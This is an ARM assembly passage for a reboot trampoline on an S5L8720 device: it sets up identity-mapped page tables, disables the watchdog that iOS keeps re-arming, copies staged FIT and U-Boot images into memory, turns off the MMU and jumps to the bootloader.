    /* clear the private L1 (4096 entries) at l1_va */
    mov   r7, #0
    mov   r8, #0
1:  str   r8, [r12, r7, lsl #2]
    add   r7, r7, #1
    cmp   r7, #0x1000
    blt   1b
    /* DRAM identity 0x080..0x0FF (1 MiB sections) */
    mov   r7, #0x080
2:  mov   r10, r7, lsl #20
    orr   r10, r10, #0xC00
    orr   r10, r10, #0x0E
    str   r10, [r12, r7, lsl #2]
    add   r7, r7, #1
    cmp   r7, #0x100
    blt   2b

    /* WDT device section 0x3C8 (strongly-ordered, AP=11) */
    ldr   r7, =0x3C8
    mov   r10, r7, lsl #20
    orr   r10, r10, #0xC00
    orr   r10, r10, #0x02
    str   r10, [r12, r7, lsl #2]

    /* alias sections L1[0x880..0x881] -> block_base(+1M): keep the PC valid
       at 0x880xxxxx across the TTBR0/TTBCR=0/TLBIALL switch. */
    ldr   r7, =0xFFF00000
    and   r9, r4, r7                 /* block_base = l1_pa & 0xFFF00000 */
    ldr   r10, =ALIAS_SECT
    orr   r10, r9, r10
    ldr   r7, =ALIAS_IDX0
    str   r10, [r12, r7, lsl #2]
    ldr   r7, =0x00100000
    add   r9, r9, r7
    ldr   r10, =ALIAS_SECT
    orr   r10, r9, r10
    ldr   r7, =ALIAS_IDX1
    str   r10, [r12, r7, lsl #2]

    /* clean the new table to RAM */
    mov   r0, r12
    add   r1, r0, #0x4000
3:  mcr   p15, 0, r0, c7, c14, 1
    add   r0, r0, #32
    cmp   r0, r1
    blo   3b
    mov   r0, #0
    mcr   p15, 0, r0, c7, c10, 4    /* DSB */

    mcr   p15, 0, r0, c13, c0, 0    /* FCSEIDR = 0 */
    mrc   p15, 0, r1, c3, c0, 0     /* enable domain 0 in old DACR */
    orr   r1, r1, #3
    mcr   p15, 0, r1, c3, c0, 0
    mcr   p15, 0, r0, c7, c5, 4     /* prefetch flush */
    mcr   p15, 0, r4, c2, c0, 0     /* TTBR0 = l1_pa (r4) */
    mcr   p15, 0, r0, c2, c0, 2     /* TTBCR = 0 */
    mcr   p15, 0, r0, c10, c0, 0    /* unlock TLB lockdown */
    mcr   p15, 0, r0, c8, c7, 0     /* TLBIALL */
    mcr   p15, 0, r0, c7, c10, 4
    mcr   p15, 0, r0, c7, c5, 4
    ldr   r0, =0x55555555           /* DACR all-client */
    mcr   p15, 0, r0, c3, c0, 0
    mov   r0, #0                    /* BTAC flush */
    mcr   p15, 0, r0, c7, c5, 6
    mcr   p15, 0, r0, c7, c10, 4
    mcr   p15, 0, r0, c7, c5, 4
    /* identity switch: bx to tramp_pa + (tr_id - _reboot_tramp) */
    adr   r0, tr_id
    adr   r1, _reboot_tramp
    sub   r0, r0, r1
    add   r0, r0, r5                 /* tramp_pa + offset */
    bx    r0
tr_id:
    /* DISABLE the S5L8720 watchdog FIRST (before the copies): iOS's
       AppleS5L8900XWatchDogTimer kext re-arms it every ~0.25 s (write
       0x1F4A00 to 0x3C800000); cpsid ifa at entry stops that servicing and
       the armed counter resets the SoC ~0.25 s later. Only offset 0x0 is
       used: 0 = disable, 0x100000 = reset, 0x1F4A00 = enable+kick. */
    ldr   r0, =0x3C800000
    mov   r1, #0
    str   r1, [r0]                   /* WDT_CTRL = 0: disable */
    ldr   r1, [r0]                   /* strongly-ordered readback: landed */

    /* copy the staged images NOW (identity-mapped, CACHED): the staging
       block (staging_pa) and both destination windows (0x09000000 /
       0x0B000000) all sit inside the identity range [0x080..0x0FF], so
       this runs through the D-cache. Cached copies keep the
       interrupt-masked window short — the prior post-MMU-off (uncached)
       copies were the reset suspect. */
    adr   r7, _reboot_tramp
    ldr   r8, [r7, #0x0C]           /* staging_pa */
    ldr   r9, [r7, #0x10]           /* fit_len */
    ldr   r10,[r7, #0x14]           /* uboot_len */
    ldr   r11,[r7, #0x18]           /* img_off */

    add   r5, r8, r11               /* fit src (identity VA == PA) */
    mov   r6, r9
    ldr   r4, =0x09000000
    bl    wa_copy

    add   r5, r8, r11               /* uboot src = base + img_off + fit_len */
    add   r5, r5, r9
    mov   r6, r10
    ldr   r4, =0x0B000000
    bl    wa_copy

    mov   r0, #0                    /* whole D clean+inv: publish images */
    mcr   p15, 0, r0, c7, c14, 0
    mcr   p15, 0, r0, c7, c10, 4
    mcr   p15, 0, r0, c7, c5, 0     /* I-cache inval x4 + 11 NOPs */
    mcr   p15, 0, r0, c7, c5, 0
    mcr   p15, 0, r0, c7, c5, 0
    mcr   p15, 0, r0, c7, c5, 0
    .rept 11
    nop
    .endr
    mcr   p15, 0, r0, c7, c10, 4
    mcr   p15, 0, r0, c7, c5, 4
    mcr   p15, 0, r0, c8, c7, 0     /* TLB invalidate */
    mrc   p15, 0, r0, c1, c0, 0     /* SCTLR: M/C/I/Z/U/TR/XP/V off, A on */
    ldr   r1, =0xEF3FC7FA
    and   r0, r0, r1
    orr   r0, r0, #0x2
    mcr   p15, 0, r0, c1, c0, 0
    mov   r0, #0
    mcr   p15, 0, r0, c7, c5, 4

    mov   r0, #0                    /* iBSS `go` contract */
    mov   r1, #0
    mov   r2, #0
    mov   r3, #0
    ldr   r4, =0x0B000000
    bx    r4

/* wa_copy: r4 = dst, r5 = src, r6 = byte count (word multiple, enforced
 * at arm time). Clobbers r0 and its r4/r5/r6 arguments, lr. Preserves
 * r7-r11. Position independent: runs identity-mapped (VA == PA) with the
 * MMU on and cached, or with the MMU off. Reached only via the `bl
 * wa_copy` calls above; MUST stay inside _reboot_tramp..end so the MEMCPY
 * at arm time carries it to the trampoline's runtime copy. */
    .arm
    .p2align 2
wa_copy:
    cmp   r6, #0
    bxeq  lr
1:  ldr   r0, [r5], #4
    str   r0, [r4], #4
    subs  r6, r6, #4
    bhi   1b
    bx    lr
    .pool
    .globl _reboot_tramp_end
_reboot_tramp_end:

#include "sb_hook.S"
